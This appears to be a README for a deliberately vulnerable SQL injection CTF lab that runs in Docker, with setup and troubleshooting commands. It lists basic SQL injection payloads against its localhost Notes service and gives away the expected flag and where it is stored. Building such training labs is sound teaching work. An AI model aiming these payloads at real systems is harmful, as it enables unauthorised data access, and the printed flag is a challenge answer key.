# CTF Microservices Challenge - Single Container Version

A SQL Injection CTF challenge running in a single Docker container using supervisord.

## 🚀 Quick Start (Single Container)

### Build and Run

**Windows PowerShell:**
```powershell
.\build-and-run.ps1
```

**Linux/Mac:**
```bash
chmod +x build-and-run.sh
./build-and-run.sh
```

**Or manually:**
```bash
# Build
docker build -t ctf-microservices:latest .

# Run
docker run -d \
  --name ctf-challenge \
  -p 8080:8080 \
  -v ctf_data:/data \
  ctf-microservices:latest
```

### Access
Open your browser: **http://localhost:8080**

## 📦 What's Inside the Container?

This single Docker container runs:
- **Nginx** (port 8080) - Frontend + reverse proxy
- **App1** (port 3001) - User Profiles Service (Safe)
- **App2** (port 3002) - Notes Service (Vulnerable to SQLi)
- **SQLite DB1** - Users database
- **SQLite DB2** - Notes database (contains FLAG)

All processes are managed by **supervisord**.

## 🔧 Container Management

### View Logs
```bash
# All services
docker logs -f ctf-challenge

# Or connect to container
docker exec -it ctf-challenge sh
tail -f /var/log/app1.out.log
tail -f /var/log/app2.out.log
tail -f /var/log/nginx.out.log
```

### Stop/Start
```bash
# Stop
docker stop ctf-challenge

# Start
docker start ctf-challenge

# Restart
docker restart ctf-challenge
```

### Remove
```bash
# Remove container
docker rm -f ctf-challenge

# Remove image
docker rmi ctf-microservices:latest

# Remove volume (database)
docker volume rm ctf_data
```

### Debug Inside Container
```bash
# Enter container shell
docker exec -it ctf-challenge sh

# Check running processes
docker exec -it ctf-challenge ps aux

# Check databases
docker exec -it ctf-challenge sqlite3 /data/app1.db "SELECT * FROM users;"
docker exec -it ctf-challenge sqlite3 /data/app2.db "SELECT * FROM notes;"

# Check supervisor status
docker exec -it ctf-challenge supervisorctl status
```

## 🎯 Challenge Objective

Find the hidden **FLAG** by exploiting SQL Injection in App2.

### Quick Solution
1. Open http://localhost:8080
2. In the "Notes" section, enter: `1 OR 1=1`
3. Click "Load Note"
4. Find the FLAG in the response!

## 📊 Architecture

```
┌──────────────────────────────────────────┐
│         Single Docker Container          │
│                                          │
│  ┌────────────────────────────────────┐ │
│  │  Nginx (Port 8080)                 │ │
│  │  ├─ Frontend (HTML/JS)             │ │
│  │  ├─ Proxy /api/app1/* → :3001     │ │
│  │  └─ Proxy /api/app2/* → :3002     │ │
│  └────────────────────────────────────┘ │
│                                          │
│  ┌──────────────┐   ┌──────────────┐   │
│  │  App1:3001   │   │  App2:3002   │   │
│  │  (Safe)      │   │  (Vulnerable)│   │
│  └──────┬───────┘   └──────┬───────┘   │
│         │                  │            │
│  ┌──────▼───────┐   ┌──────▼───────┐   │
│  │ DB1.sqlite   │   │ DB2.sqlite   │   │
│  │ (users)      │   │ (notes+FLAG) │   │
│  └──────────────┘   └──────────────┘   │
│                                          │
│       All managed by supervisord        │
└──────────────────────────────────────────┘
```

## 🔓 Exploitation

### SQL Injection Payloads

**Basic:**
```
http://localhost:8080/api/app2/note?id=1 OR 1=1
```

**UNION-based:**
```
http://localhost:8080/api/app2/note?id=999 UNION SELECT id, title, content, author, created_at FROM notes
```

**String-based:**
```
http://localhost:8080/api/app2/search?q=Welcome' OR '1'='1
```

### Expected FLAG
```
FLAG{SQLi_Is_Dangerous_Use_Prepared_Statements!}
```

## 🛠️ Troubleshooting

### Container won't start
```bash
# Check logs
docker logs ctf-challenge

# Rebuild from scratch
docker rm -f ctf-challenge
docker rmi ctf-microservices:latest
docker build --no-cache -t ctf-microservices:latest .
docker run -d --name ctf-challenge -p 8080:8080 ctf-microservices:latest
```

### Can't access port 8080
```bash
# Check if port is in use
netstat -ano | findstr :8080    # Windows
lsof -i :8080                   # Linux/Mac

# Use different port
docker run -d --name ctf-challenge -p 9090:8080 ctf-microservices:latest
# Then access: http://localhost:9090
```

### Database not initializing
```bash
# Remove volume and restart
docker rm -f ctf-challenge
docker volume rm ctf_data
docker run -d --name ctf-challenge -p 8080:8080 -v ctf_data:/data ctf-microservices:latest
```

### Services not responding
```bash
# Check supervisor status
docker exec -it ctf-challenge supervisorctl status

# Restart a service
docker exec -it ctf-challenge supervisorctl restart app1
docker exec -it ctf-challenge supervisorctl restart app2
docker exec -it ctf-challenge supervisorctl restart nginx
```

## 📁 File Structure

```
ctf-microservices/
├── Dockerfile                    # Single container build file
├── supervisord.conf              # Process manager config
├── build-and-run.sh             # Linux/Mac startup script
├── build-and-run.ps1            # Windows PowerShell script
├── app1/                        # User Profiles Service
│   ├── index.js
│   └── package.json
├── app2/                        # Notes Service (Vulnerable)
│   ├── index.js
│   └── package.json
├── frontend/
│   └── index.html               # Frontend UI
├── nginx/
│   └── nginx.conf               # Nginx configuration
├── README-SINGLE-CONTAINER.md   # This file
├── EXPLOITATION_GUIDE.md        # Detailed exploitation guide
└── QUICKSTART.md                # Quick reference
```

## 🎓 Learning Objectives

1. Understand microservice architecture (even in single container)
2. Learn SQL Injection vulnerabilities
3. Practice exploitation techniques
4. Compare safe vs vulnerable code
5. Learn proper security practices (parameterized queries)

## 📝 Notes

- This is an **intentional vulnerability** for educational purposes
- **NEVER** deploy code like this in production
- Always use **parameterized queries** or **prepared statements**
- The single-container approach is for easy deployment, but maintains logical separation of services

## 🔗 Additional Resources

- Full documentation: `README.md`
- Exploitation guide: `EXPLOITATION_GUIDE.md`
- Quick reference: `QUICKSTART.md`

---

**Made with ❤️ for CTF learning**

**Flag Location:** SQLite DB2 → notes table → row with title "Admin Secret"
